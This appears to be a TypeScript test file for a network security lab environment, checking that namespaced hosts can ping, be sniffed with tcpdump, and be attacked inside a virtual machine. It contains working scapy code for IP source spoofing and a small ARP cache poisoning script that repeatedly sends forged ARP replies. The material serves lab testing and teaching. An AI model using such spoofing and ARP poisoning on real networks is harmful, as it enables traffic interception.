import { describe, test, before, after } from "node:test";
import assert from "node:assert/strict";
import { bootVm, sh, type Vm } from "../../src/vm/boot.ts";

const LIB = ". /usr/local/lib/seed/lab.sh; set -euo pipefail; ";
/** Waits for tcpdump (started with stderr to FILE) to print "listening on". */
const waitListening = (file: string) => `for i in $(seq 300); do grep -q 'listening on' ${file} 2>/dev/null && break; sleep 0.1; done`;

describe("S2: bare network namespaces in unkernel", { timeout: 1_200_000 }, () => {
  let m: Vm;
  before(async () => {
    m = await bootVm({ memoryMiB: 1024, cpus: 2 });
    await sh(m.vm, LIB + [
      "seed_lan seednet 10.9.0.1/24",
      "seed_host hosta seednet 10.9.0.5/24 10.9.0.1",
      "seed_host hostb seednet 10.9.0.6/24 10.9.0.1",
      "seed_host hostm seednet 10.9.0.105/24 10.9.0.1",
    ].join("; "));
  });
  after(async () => {
    await m?.stop();
  });

  test("ping works between hosts and with the main namespace", async () => {
    await sh(m.vm, "ip netns exec hosta ping -c 2 -W 3 10.9.0.6 && ip netns exec hosta ping -c 1 -W 3 10.9.0.1 && ping -c 1 -W 3 10.9.0.105");
  });

  test("tcpdump on the bridge sees traffic between two hosts", async () => {
    const out = await sh(m.vm, [
      "tcpdump -i seednet -nn -l -c 4 'icmp and host 10.9.0.5 and host 10.9.0.6' > /tmp/s2-dump 2> /tmp/s2-dump-err &",
      waitListening("/tmp/s2-dump-err"),
      "ip netns exec hosta ping -c 3 -i 0.5 10.9.0.6 > /dev/null",
      "wait",
      "cat /tmp/s2-dump",
    ].join("\n"), { timeoutMs: 120_000 });
    assert.match(out, /10\.9\.0\.5 > 10\.9\.0\.6: ICMP echo request/);
    assert.match(out, /10\.9\.0\.6 > 10\.9\.0\.5: ICMP echo reply/);
  });

  test("a spoofed echo request makes A reply to the spoofed source", async () => {
    const out = await sh(m.vm, [
      "ip netns exec hostb timeout 170 tcpdump -i eth0 -nn -l -c 1 'icmp[icmptype] == icmp-echoreply and src 10.9.0.5' > /tmp/s2-reply 2> /tmp/s2-reply-err &",
      waitListening("/tmp/s2-reply-err"),
      `python3 -c 'from scapy.all import IP, ICMP, send; send(IP(src="10.9.0.6", dst="10.9.0.5")/ICMP(id=0x5eed, seq=1), verbose=0)'`,
      "wait",
      "cat /tmp/s2-reply",
    ].join("\n"), { timeoutMs: 180_000 });
    assert.match(out, /10\.9\.0\.5 > 10\.9\.0\.6: ICMP echo reply, id 24301/);
  });

  test("a spoofed ARP reply poisons A's cache", async () => {
    const out = await sh(m.vm, [
      "ip netns exec hosta ping -c 1 -W 3 10.9.0.6 > /dev/null",
      "sleep 2",
      "amac=$(ip netns exec hosta cat /sys/class/net/eth0/address)",
      "mmac=$(ip netns exec hostm cat /sys/class/net/eth0/address)",
      // Resend like a real poisoner: B's own ARP traffic for A (its probe a few seconds
      // after the ping) can overwrite one spoofed reply on a slow runner.
      "cat > /tmp/s2-arp.py <<'PY'",
      "import subprocess, sys, time",
      "from scapy.all import Ether, ARP, sendp",
      "amac, mmac = sys.argv[1], sys.argv[2]",
      "p = Ether(src=mmac, dst=amac)/ARP(op=2, psrc='10.9.0.6', hwsrc=mmac, pdst='10.9.0.5', hwdst=amac)",
      "for _ in range(6):",
      "    sendp(p, iface='eth0', verbose=0)",
      "    time.sleep(1)",
      "    if mmac in subprocess.run(['ip', '-n', 'hosta', 'neigh', 'show', '10.9.0.6'], capture_output=True, text=True).stdout: break",
      "PY",
      'ip netns exec hostm python3 /tmp/s2-arp.py "$amac" "$mmac"',
      'echo "M=$mmac"',
      "ip -n hosta neigh show 10.9.0.6",
    ].join("\n"), { timeoutMs: 180_000 });
    const mmac = /^M=(\S+)$/m.exec(out)?.[1];
    assert.ok(mmac, out);
    assert.match(out, new RegExp(`lladdr ${mmac}`));
  });
});
